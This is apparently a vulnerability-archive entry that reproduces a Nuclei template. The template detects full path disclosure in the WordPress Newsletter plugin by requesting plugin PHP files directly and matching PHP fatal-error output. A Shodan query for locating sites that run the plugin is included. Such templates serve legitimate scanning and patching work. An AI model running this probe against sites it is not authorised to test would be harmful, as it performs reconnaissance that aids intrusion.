---
title: 'wp-newsletter-fpd: WordPress Plugin Newsletter - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin Newsletter
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-newsletter-fpd.yaml
biupoc_url: https://poc.biu.life/ti/JQCD-y_8v0XMyJ_edPN8_cQm_urgG-92W814baiFiEcWPzcSZPKICPhnImSoaw9ePbOnh--HClUx4MErTTY37WIKPb9xgc9CWqWhbuJ6Lv_7qtjvecE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-newsletter-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-newsletter-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159804230
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-newsletter-fpd: WordPress Plugin Newsletter - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JQCD-y_8v0XMyJ_edPN8_cQm_urgG-92W814baiFiEcWPzcSZPKICPhnImSoaw9ePbOnh--HClUx4MErTTY37WIKPb9xgc9CWqWhbuJ6Lv_7qtjvecE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Newsletter
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin Newsletter plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-newsletter-fpd

info:
  name: WordPress Plugin Newsletter - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Newsletter plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/newsletter/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/newsletter/"
  tags: debug,wordpress,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/newsletter/admin.php"
      - "{{BaseURL}}/wp-content/plugins/newsletter/emails/blocks/footer/block.php"
      - "{{BaseURL}}/wp-content/plugins/newsletter/emails/blocks/cta/block.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/plugins/newsletter/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 490a004630440220073814c58d4a3db2335987604b3f7a0caed4a2844c9f4883b5403f88b4894ad502203ba193b0134f194f9db303bb334ee0f4b1723e252cf0f8ae4faec18a64a92aa4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-newsletter-fpd-wordpress-plugin-newsletter-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-newsletter-fpd-wordpress-plugin-newsletter-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-newsletter-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-newsletter-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-newsletter-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159804230
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
